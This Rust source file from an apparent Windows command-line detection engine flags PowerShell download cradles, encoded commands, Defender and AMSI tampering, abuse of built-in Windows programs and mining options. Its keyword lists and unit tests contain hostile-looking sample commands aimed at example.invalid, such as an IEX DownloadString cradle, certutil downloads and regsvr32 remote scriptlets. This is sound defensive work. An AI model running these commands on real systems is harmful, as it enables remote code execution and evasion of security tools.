//! Command-line analysis shared by the process and startup rules.
//!
//! Evasion answers are in docs/DETECTIONS.md. In short: the program is identified by the original
//! file name in its version data as well as its current name, quote/caret/backtick noise is removed
//! before matching, abbreviated PowerShell switches are expanded, and base64 is decoded.

use crate::paths::{self, SystemPaths};
use base64::Engine;
use base64::alphabet;
use base64::engine::{DecodePaddingMode, GeneralPurpose, GeneralPurposeConfig};

const MAX_DECODE_BYTES: usize = 256 * 1024;
const MAX_DEPTH: u8 = 2;

const BASE64: GeneralPurpose = GeneralPurpose::new(
    &alphabet::STANDARD,
    GeneralPurposeConfig::new()
        .with_decode_padding_mode(DecodePaddingMode::Indifferent)
        .with_decode_allow_trailing_bits(true),
);

/// Windows programs that are often abused to run or fetch code.
pub const LOLBINS: &[&str] = &[
    "bitsadmin",
    "certutil",
    "cmd",
    "cmstp",
    "cscript",
    "installutil",
    "msbuild",
    "mshta",
    "powershell",
    "pwsh",
    "regasm",
    "regsvcs",
    "regsvr32",
    "rundll32",
    "vssadmin",
    "wmic",
    "wscript",
];

/// Programs whose job is to run commands or scripts. `stem` is the lower-case name without
/// extension.
pub fn is_shell_or_script_host(stem: &str) -> bool {
    matches!(stem, "cmd" | "powershell" | "pwsh" | "wscript" | "cscript" | "mshta" | "bash" | "wsl")
}

/// One suspicious trait of a command line.
#[derive(Clone, Debug, PartialEq)]
pub struct Hit {
    pub rule: &'static str,
    pub weight: u8,
    pub mitre: &'static str,
    pub reason: &'static str,
    /// Decoded script text, still raw.
    pub decoded: Option<String>,
}

fn hit(rule: &'static str, weight: u8, mitre: &'static str, reason: &'static str) -> Hit {
    Hit { rule, weight, mitre, reason, decoded: None }
}

/// Splits like `CommandLineToArgvW`, simplified: quotes group and `\"` is a literal quote.
pub fn split_args(cmd: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut cur = String::new();
    let (mut quoted, mut started) = (false, false);
    let mut chars = cmd.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\\' if chars.peek() == Some(&'"') => {
                chars.next();
                cur.push('"');
                started = true;
            }
            '"' => {
                quoted = !quoted;
                started = true;
            }
            c if c.is_whitespace() && !quoted => {
                if started {
                    args.push(std::mem::take(&mut cur));
                    started = false;
                }
            }
            c => {
                cur.push(c);
                started = true;
            }
        }
    }
    if started {
        args.push(cur);
    }
    args
}

/// Lower case, without the characters used to break up keywords (`^`, backtick, quotes, joins).
fn flatten(s: &str) -> String {
    let joined = s.to_lowercase().replace("'+'", "").replace("\"+\"", "").replace("' + '", "");
    joined.chars().filter(|c| !matches!(c, '^' | '`' | '"' | '\'')).collect()
}

fn any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

fn word(hay: &str, needle: &str) -> bool {
    hay.match_indices(needle).any(|(i, _)| {
        let edge = |c: Option<char>| c.is_none_or(|c| !c.is_alphanumeric() && c != '-' && c != '_');
        edge(hay[..i].chars().next_back()) && edge(hay[i + needle.len()..].chars().next())
    })
}

/// `program` is the lower-case stem of the *effective* program (original name if known).
pub fn analyze(program: &str, cmd: &str, sys: &SystemPaths) -> Vec<Hit> {
    let mut hits = Vec::new();
    analyze_at(program, cmd, sys, 0, &mut hits);
    const MINER: &[&str] = &[
        "stratum+tcp:",
        "stratum+ssl:",
        "stratum2+tcp:",
        "--donate-level",
        "--randomx",
        "--algo=rx/",
        "-a rx/0",
        "--coin=monero",
        "--coin monero",
    ];
    // Shells are skipped: a command that merely mentions these words (grep, an AI agent) is not a miner.
    if !is_shell_or_script_host(program) && any(&flatten(cmd), MINER) {
        hits.push(hit("CMD-MINER", 85, "T1496", "The command line contains cryptocurrency-mining options."));
    }
    // Keep only the strongest hit per rule, so one trick is not counted twice.
    hits.sort_by(|a, b| a.rule.cmp(b.rule).then(b.weight.cmp(&a.weight)));
    hits.dedup_by(|next, kept| next.rule == kept.rule);
    hits
}

fn analyze_at(program: &str, cmd: &str, sys: &SystemPaths, depth: u8, hits: &mut Vec<Hit>) {
    match program {
        "powershell" | "pwsh" | "powershell_ise" => {
            powershell(&split_args(cmd), &flatten(cmd), sys, depth, hits);
        }
        "cmd" => {
            if depth < MAX_DEPTH
                && let Some((next, tail)) = inner_command(&cmd.replace('^', ""))
            {
                analyze_at(&next, &tail, sys, depth + 1, hits);
            }
        }
        _ => lolbin(program, &split_args(cmd), &flatten(cmd), sys, hits),
    }
}

/// Finds an interpreter started by cmd, as in `cmd /c "powershell -enc ..."`.
fn inner_command(cmd: &str) -> Option<(String, String)> {
    let args = split_args(cmd);
    let next = args
        .iter()
        .skip(1)
        .flat_map(|a| a.split([' ', '&', '|', '(']))
        .map(paths::stem)
        .find(|s| s != "cmd" && LOLBINS.contains(&s.as_str()))?;
    let at = cmd.to_lowercase().find(&next)?;
    let tail = cmd.get(at..)?.trim_end();
    // Drop the quote that closed `cmd /c "..."`.
    let unbalanced = tail.matches('"').count() % 2 == 1;
    let tail = if unbalanced { tail.strip_suffix('"').unwrap_or(tail) } else { tail };
    Some((next, tail.to_owned()))
}

fn powershell(args: &[String], flat: &str, sys: &SystemPaths, depth: u8, hits: &mut Vec<Hit>) {
    let mut hidden = false;
    let mut bypass = false;
    for (i, arg) in args.iter().enumerate() {
        // PowerShell accepts '-', '/', and several Unicode dashes, plus any unambiguous prefix.
        let Some(rest) = arg.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']) else { continue };
        let (switch, attached) = match rest.split_once(':') {
            Some((s, v)) => (s, Some(v)),
            None => (rest, None),
        };
        let switch = switch.replace(['`', '^'], "").to_lowercase();
        if switch.is_empty() {
            continue;
        }
        let value = attached.or_else(|| args.get(i + 1).map(String::as_str)).unwrap_or("");
        let low = value.to_lowercase();
        if "encodedcommand".starts_with(&switch) || switch == "ec" {
            if value.len() >= 8 {
                encoded(value, sys, depth, hits);
            }
        } else if "windowstyle".starts_with(&switch) {
            hidden |= low == "1" || (!low.is_empty() && "hidden".starts_with(&low));
        } else if switch == "ep" || (switch.starts_with("ex") && "executionpolicy".starts_with(&switch)) {
            bypass |= matches!(low.as_str(), "bypass" | "unrestricted" | "0" | "4");
        } else if "command".starts_with(&switch) || "file".starts_with(&switch) {
            break; // Everything after this belongs to the script.
        }
    }
    if hidden {
        hits.push(hit("CMD-PS-HIDDEN", 15, "T1564.003", "PowerShell was started with a hidden window."));
    } else if bypass {
        hits.push(hit(
            "CMD-PS-HIDDEN",
            8,
            "T1059.001",
            "PowerShell was started with script execution policy turned off.",
        ));
    }
    script_text(flat, hits);
}

fn encoded(blob: &str, sys: &SystemPaths, depth: u8, hits: &mut Vec<Hit>) {
    let mut h =
        hit("CMD-PS-ENC", 28, "T1027.010", "PowerShell was given a base64-encoded command, which hides what it runs.");
    let clean: String = blob.chars().filter(|c| !c.is_whitespace() && !matches!(c, '"' | '\'')).collect();
    let decoded =
        (clean.len() <= MAX_DECODE_BYTES).then(|| BASE64.decode(clean.as_bytes()).ok()).flatten().map(|bytes| {
            let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|b| u16::from_le_bytes(*b)).collect();
            String::from_utf16_lossy(&units)
        });
    if let Some(text) = decoded {
        script_text(&flatten(&text), hits);
        if depth < MAX_DEPTH
            && let Some(tail) = text.to_lowercase().find("powershell").and_then(|at| text.get(at..))
        {
            analyze_at("powershell", tail, sys, depth + 1, hits);
        }
        h.decoded = Some(text);
    } else {
        h.weight = 40;
        h.reason = "PowerShell was given an encoded command that could not be decoded.";
    }
    hits.push(h);
}

/// Checks on PowerShell script text, whether typed or decoded. `s` must be flattened.
fn script_text(s: &str, hits: &mut Vec<Hit>) {
    let fetch = any(
        s,
        &[
            "downloadstring",
            "downloadfile",
            "downloaddata",
            "openread(",
            "invoke-webrequest",
            "invoke-restmethod",
            "start-bitstransfer",
            "net.webclient",
            "httpclient",
        ],
    ) || ["iwr", "irm", "wget", "curl"].iter().any(|w| word(s, w));
    let run = any(s, &["invoke-expression", "start-process", "[reflection.assembly]::load", "scriptblock]::create"])
        || word(s, "iex");
    if fetch && run {
        hits.push(hit("CMD-PS-CRADLE", 55, "T1105", "PowerShell downloads something and runs it in the same command."));
    }
    if any(s, &["amsiutils", "amsiinitfailed", "amsiscanbuffer"]) {
        hits.push(hit(
            "CMD-TAMPER",
            85,
            "T1562.001",
            "The command refers to the internals of Windows' script scanner (AMSI), which is typical of bypass attempts.",
        ));
    } else if any(s, &["set-mppreference", "add-mppreference"]) && any(s, &["exclusion", "disable"]) {
        hits.push(hit(
            "CMD-TAMPER",
            70,
            "T1562.001",
            "The command changes Defender exclusions or turns protection off.",
        ));
    }
    if s.contains("frombase64string") && (run || any(s, &["gzipstream", "deflatestream"])) {
        hits.push(hit("CMD-PS-UNPACK", 45, "T1027", "PowerShell unpacks hidden data and runs it."));
    }
}

fn has_remote(flat: &str) -> bool {
    any(flat, &["http:", "https:", "ftp:", "file://"])
        || flat
            .split([' ', ',', ':', '='])
            .any(|w| w.starts_with(r"\\") && !w.starts_with(r"\\.\") && !w.starts_with(r"\\?\"))
}

fn writable_arg(args: &[String], sys: &SystemPaths) -> bool {
    args.iter().skip(1).any(|a| {
        // `rundll32 path.dll,Entry` and `/switch:path` forms.
        let a = a.split(',').next().unwrap_or(a);
        a.find(":\\")
            .and_then(|i| i.checked_sub(1))
            .and_then(|i| a.get(i..))
            .is_some_and(|p| paths::classify(&paths::normalize(p), sys).user_writable())
    })
}

fn lolbin(program: &str, args: &[String], flat: &str, sys: &SystemPaths, hits: &mut Vec<Hit>) {
    let writable = || writable_arg(args, sys);
    let found = match program {
        "mshta" if has_remote(flat) || any(flat, &["javascript:", "vbscript:", "about:"]) => {
            (75, "T1218.005", "mshta was told to run script from a web address or directly from the command line.")
        }
        "mshta" => (35, "T1218.005", "mshta is running an HTML application. Few modern programs need this."),
        "rundll32" if any(flat, &["javascript:", "vbscript:", "mshtml"]) => {
            (80, "T1218.011", "rundll32 was told to run script instead of a normal DLL function.")
        }
        "rundll32" if flat.contains("comsvcs") && any(flat, &["minidump", "#24", "#-"]) => (
            90,
            "T1003.001",
            "rundll32 is using a Windows DLL to dump another process's memory, a known way to steal passwords.",
        ),
        "rundll32" if has_remote(flat) => (65, "T1218.011", "rundll32 is loading code from a network location."),
        "rundll32" if writable() => {
            (40, "T1218.011", "rundll32 is loading a DLL from a folder that any program of yours can write to.")
        }
        "regsvr32" if has_remote(flat) => (80, "T1218.010", "regsvr32 is loading a script from a network location."),
        "regsvr32" if flat.contains("scrobj") => (65, "T1218.010", "regsvr32 is running a script component."),
        "regsvr32" if writable() => {
            (35, "T1218.010", "regsvr32 is loading a DLL from a folder that any program of yours can write to.")
        }
        "certutil" if any(flat, &["urlcache", "verifyctl", "-url", "/url"]) && has_remote(flat) => (
            75,
            "T1105",
            "certutil is downloading a file. It is a certificate tool and is rarely used for that legitimately.",
        ),
        "certutil" if any(flat, &["-decode", "/decode"]) => {
            (45, "T1140", "certutil is decoding a file, a common way to unpack hidden programs.")
        }
        "bitsadmin" if flat.contains("setnotifycmdline") => {
            (70, "T1197", "bitsadmin sets a program to run after a transfer, which can be used to stay on a PC.")
        }
        "bitsadmin" if any(flat, &["/transfer", "-transfer", "addfile"]) => {
            (55, "T1197", "bitsadmin is downloading a file in the background.")
        }
        "wmic" if flat.contains("format:") && has_remote(flat) => {
            (80, "T1220", "wmic is loading a script from a network location.")
        }
        "wmic" if flat.contains("shadowcopy") && flat.contains("delete") => {
            (90, "T1490", "wmic is deleting Windows restore points, a typical ransomware step.")
        }
        "wmic" if ["process", "call", "create"].iter().all(|w| flat.contains(w)) => {
            (50, "T1047", "wmic is starting another program, which hides the real parent.")
        }
        "vssadmin" if flat.contains("delete") && flat.contains("shadows") => {
            (90, "T1490", "vssadmin is deleting Windows restore points, a typical ransomware step.")
        }
        "cmstp" if any(flat, &["/s", "/ni", "/au", "-s"]) => {
            (50, "T1218.003", "cmstp is silently installing a connection profile, which can run code.")
        }
        "wscript" | "cscript" if has_remote(flat) => {
            (65, "T1059.005", "A script host is running a script from a network location.")
        }
        "wscript" | "cscript" if writable() => {
            (30, "T1059.005", "A script host is running a script from a folder that any program of yours can write to.")
        }
        "msbuild" | "installutil" | "regasm" | "regsvcs" if any(flat, &[r"\temp\", r"\public\", r"\downloads\"]) => {
            (40, "T1127", "A .NET developer tool is running a file from a temporary or download folder.")
        }
        _ => return,
    };
    hits.push(hit("CMD-LOLBIN", found.0, found.1, found.2));
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(program: &str, cmd: &str) -> Vec<(&'static str, u8)> {
        analyze(program, cmd, &SystemPaths::default()).iter().map(|h| (h.rule, h.weight)).collect()
    }

    fn has(program: &str, cmd: &str, rule: &str) -> bool {
        run(program, cmd).iter().any(|(r, _)| *r == rule)
    }

    fn enc(script: &str) -> String {
        let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
        BASE64.encode(bytes)
    }

    #[test]
    fn splits_arguments() {
        assert_eq!(split_args(r#""C:\a b\x.exe" /c "one two" three"#), [r"C:\a b\x.exe", "/c", "one two", "three"]);
        assert_eq!(split_args(r#"a "" "x \"y\" z""#), ["a", "", "x \"y\" z"]);
    }

    #[test]
    fn encoded_powershell_is_decoded() {
        for sw in ["-e", "-en", "-enc", "-EncodedCommand", "/ec", "\u{2013}enc", "-e`nc"] {
            let cmd = format!("powershell.exe -nop {sw} {}", enc("Write-Output 'hello world'"));
            let hits = analyze("powershell", &cmd, &SystemPaths::default());
            assert_eq!(hits.len(), 1, "{sw}: {hits:?}");
            assert_eq!(hits[0].decoded.as_deref(), Some("Write-Output 'hello world'"), "{sw}");
        }
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')";
        assert!(has("powershell", &format!("powershell -enc {}", enc(script)), "CMD-PS-CRADLE"));
    }

    #[test]
    fn execution_policy_is_not_encoded_command() {
        assert_eq!(
            run("powershell", r"powershell -ExecutionPolicy Bypass -File C:\dev\build.ps1"),
            [("CMD-PS-HIDDEN", 8)]
        );
        assert!(run("powershell", "powershell -NoProfile -Command Get-Process").is_empty());
    }

    #[test]
    fn sees_through_noise_and_cmd() {
        assert!(has("powershell", "powershell -c I`EX(i`wr http://example.invalid/a)", "CMD-PS-CRADLE"));
        assert!(has(
            "powershell",
            "powershell -c \"& ('Invoke-Exp'+'ression') (irm example.invalid)\"",
            "CMD-PS-CRADLE"
        ));
        let cmd = format!("cmd.exe /c pow^ershell -enc {}", enc("Get-Date; Get-Date"));
        assert!(has("cmd", &cmd, "CMD-PS-ENC"));
        assert!(has("cmd", "cmd /c \"certutil -urlcache -f http://example.invalid/a a.txt\"", "CMD-LOLBIN"));
    }

    #[test]
    fn tampering_and_unpacking() {
        assert!(has("powershell", r"powershell Add-MpPreference -ExclusionPath C:\x", "CMD-TAMPER"));
        assert!(!has("powershell", "powershell Get-MpPreference", "CMD-TAMPER"));
        assert!(has("powershell", "powershell -c \"iex ([Convert]::FromBase64String('AAAA'))\"", "CMD-PS-UNPACK"));
        assert!(!has("powershell", "powershell -c \"[Convert]::FromBase64String('AAAA')\"", "CMD-PS-UNPACK"));
    }

    #[test]
    fn lolbins_suspicious() {
        for (p, c) in [
            ("mshta", "mshta http://example.invalid/a.hta"),
            ("rundll32", r"rundll32.exe C:\Users\me\AppData\Local\Temp\a.dll,Run"),
            ("rundll32", r"rundll32 \\host\share\a.dll,Run"),
            ("regsvr32", "regsvr32 /s /n /u /i:http://example.invalid/a.sct scrobj.dll"),
            ("certutil", "certutil.exe -urlcache -split -f https://example.invalid/a a"),
            ("bitsadmin", "bitsadmin /transfer job http://example.invalid/a C:\\a"),
            ("wmic", "wmic process call create notepad"),
            ("wscript", r"wscript C:\Users\me\Downloads\a.js"),
        ] {
            assert!(has(p, c, "CMD-LOLBIN"), "{c}");
        }
        assert!(has("xyz", "xyz -o stratum+tcp://pool.example.invalid:3333", "CMD-MINER"));
    }

    #[test]
    fn lolbins_benign() {
        for (p, c) in [
            ("rundll32", r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL"),
            ("regsvr32", r"regsvr32 /s C:\Windows\System32\msxml3.dll"),
            ("certutil", "certutil -hashfile a.zip SHA256"),
            ("wmic", "wmic cpu get name"),
            ("msbuild", r"msbuild C:\dev\app\app.sln /m"),
            ("cmd", "cmd.exe /d /s /c \"npm run dev\""),
            ("bash", "bash -c \"grep -r stratum+tcp: src\""),
            ("node", r"node C:\dev\server.js --url http://localhost:3000"),
        ] {
            assert!(run(p, c).is_empty(), "{c}: {:?}", run(p, c));
        }
    }
}
